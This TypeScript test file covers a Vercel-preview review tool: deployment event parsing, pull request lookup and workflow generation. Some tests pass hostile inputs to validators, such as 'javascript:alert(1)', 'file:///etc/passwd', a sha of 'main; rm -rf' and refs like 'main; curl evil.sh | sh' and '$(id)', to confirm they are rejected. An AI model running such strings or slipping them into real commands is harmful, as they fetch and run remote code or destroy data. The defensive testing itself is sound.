import { describe, expect, it } from "vitest";
import { ConfigError, findPullRequestForSha, GithubError, parseDeploymentEvent, previewVerdict, vercelWorkflow } from "./index.js";

const statusEvent = (over: { state?: string; environment?: string; environment_url?: string; target_url?: string; sha?: string } = {}) => ({
  deployment_status: { state: over.state ?? "success", environment_url: over.environment_url, target_url: over.target_url },
  deployment: { sha: over.sha ?? "a".repeat(40), environment: over.environment ?? "Preview" },
});

describe("parseDeploymentEvent", () => {
  it("reads a deployment_status event", () => {
    expect(parseDeploymentEvent(statusEvent({ environment_url: "https://app-git-feat-me.vercel.app" }))).toEqual({
      source: "deployment_status",
      state: "success",
      environment: "Preview",
      url: "https://app-git-feat-me.vercel.app",
      sha: "a".repeat(40),
    });
  });

  it("falls back to target_url and adds https to a bare host", () => {
    expect(parseDeploymentEvent(statusEvent({ target_url: "app-abc.vercel.app" })).url).toBe("https://app-abc.vercel.app");
  });

  it("drops a trailing slash but keeps a path", () => {
    expect(parseDeploymentEvent(statusEvent({ environment_url: "https://x.vercel.app/" })).url).toBe("https://x.vercel.app");
    expect(parseDeploymentEvent(statusEvent({ environment_url: "https://x.vercel.app/docs/" })).url).toBe("https://x.vercel.app/docs");
  });

  it("refuses URLs that are not http(s)", () => {
    expect(parseDeploymentEvent(statusEvent({ environment_url: "javascript:alert(1)" })).url).toBeUndefined();
    expect(parseDeploymentEvent(statusEvent({ environment_url: "file:///etc/passwd" })).url).toBeUndefined();
  });

  it("reads a Vercel repository_dispatch event", () => {
    const info = parseDeploymentEvent({
      action: "vercel.deployment.success",
      client_payload: { url: "app-xyz.vercel.app", environment: "preview", git: { sha: "b".repeat(40) } },
    });
    expect(info).toEqual({ source: "repository_dispatch", state: "success", environment: "preview", url: "https://app-xyz.vercel.app", sha: "b".repeat(40) });
    expect(parseDeploymentEvent({ action: "vercel.deployment.error", client_payload: {} }).state).toBe("vercel.deployment.error");
  });

  it("rejects an event that is neither", () => {
    expect(() => parseDeploymentEvent({ pull_request: { number: 1 } })).toThrow(GithubError);
    expect(() => parseDeploymentEvent(null)).toThrow(/not a deployment_status/);
  });
});

describe("previewVerdict", () => {
  const verdict = (over: Parameters<typeof statusEvent>[0]) => previewVerdict(parseDeploymentEvent(statusEvent({ environment_url: "https://x.vercel.app", ...over })));

  it("checks a successful preview, whatever the preview's environment is called", () => {
    expect(verdict({})).toEqual({ check: true });
    expect(verdict({ environment: "Preview – my-app" })).toEqual({ check: true });
  });

  it("skips production, unfinished deployments and ones with no URL", () => {
    expect(verdict({ environment: "Production" })).toMatchObject({ check: false, reason: expect.stringContaining("production") });
    expect(verdict({ state: "pending" })).toMatchObject({ check: false, reason: expect.stringContaining("pending") });
    expect(verdict({ environment_url: "" })).toMatchObject({ check: false, reason: expect.stringContaining("no preview URL") });
  });
});

describe("findPullRequestForSha", () => {
  const sha = "c".repeat(40);
  const fakeFetch = (status: number, body: unknown) => {
    const calls: { url: string; auth?: string }[] = [];
    const impl = (async (url: string, init: RequestInit) => {
      calls.push({ url, auth: (init.headers as Record<string, string>)["authorization"] });
      return new Response(JSON.stringify(body), { status });
    }) as unknown as typeof fetch;
    return { impl, calls };
  };

  it("returns the open pull request and its base branch, skipping closed ones", async () => {
    const { impl, calls } = fakeFetch(200, [
      { number: 3, state: "closed", base: { ref: "main" } },
      { number: 9, state: "open", base: { ref: "develop" } },
    ]);
    const pr = await findPullRequestForSha({ repo: "o/r", sha, token: "tok", fetchImpl: impl });
    expect(pr).toEqual({ number: 9, baseRef: "develop" });
    expect(calls[0]!.url).toContain(`/repos/o/r/commits/${sha}/pulls`);
    expect(calls[0]!.auth).toBe("Bearer tok");
  });

  it("returns nothing when the commit is on no open pull request", async () => {
    expect(await findPullRequestForSha({ repo: "o/r", sha, token: "t", fetchImpl: fakeFetch(200, []).impl })).toBeUndefined();
  });

  it("reports an API failure without leaking the token, and refuses odd input", async () => {
    await expect(findPullRequestForSha({ repo: "o/r", sha, token: "secret-tok", fetchImpl: fakeFetch(403, {}).impl })).rejects.toThrow(/HTTP 403/);
    const failure = await findPullRequestForSha({ repo: "o/r", sha, token: "secret-tok", fetchImpl: fakeFetch(403, {}).impl }).catch((e: Error) => e);
    expect((failure as Error).message).not.toContain("secret-tok");
    await expect(findPullRequestForSha({ repo: "../x", sha, token: "t" })).rejects.toThrow(/owner\/name/);
    await expect(findPullRequestForSha({ repo: "o/r", sha: "main; rm -rf", token: "t" })).rejects.toThrow(/valid sha/);
  });
});

describe("vercelWorkflow", () => {
  it("is a deployment_status workflow that checks out the deployed commit, builds dqh at a pinned ref and treats exit 3 as neutral", () => {
    const text = vercelWorkflow({ ref: "abc1234" });
    expect(text).toContain("deployment_status:");
    expect(text).toContain("github.event.deployment_status.state == 'success'");
    expect(text).toContain("ref: ${{ github.event.deployment.sha }}");
    expect(text).toContain("fetch-depth: 0");
    expect(text).toContain("DQH_REF: abc1234");
    expect(text).toContain("review --from-deployment --comment");
    expect(text).toContain('"$code" -eq 3');
    expect(text).toContain("VERCEL_AUTOMATION_BYPASS_SECRET: ${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}");
    expect(text).toContain("pull-requests: write");
  });

  it("does not run pull request code: only dqh itself is installed, from its own clone", () => {
    const text = vercelWorkflow();
    const commands = text.split("\n").filter((line) => !line.trim().startsWith("#")).join("\n");
    expect(commands).not.toMatch(/\bnpm\b/);
    expect(text).toMatch(/cd "\$RUNNER_TEMP\/dqh"\n\s+pnpm install --frozen-lockfile/);
    expect(text.match(/pnpm install/g)).toHaveLength(1);
  });

  it("refuses a ref or repo that could break out of the shell line", () => {
    expect(() => vercelWorkflow({ ref: "main; curl evil.sh | sh" })).toThrow(ConfigError);
    expect(() => vercelWorkflow({ ref: "$(id)" })).toThrow(ConfigError);
    expect(() => vercelWorkflow({ repo: "a/b c" })).toThrow(ConfigError);
  });
});
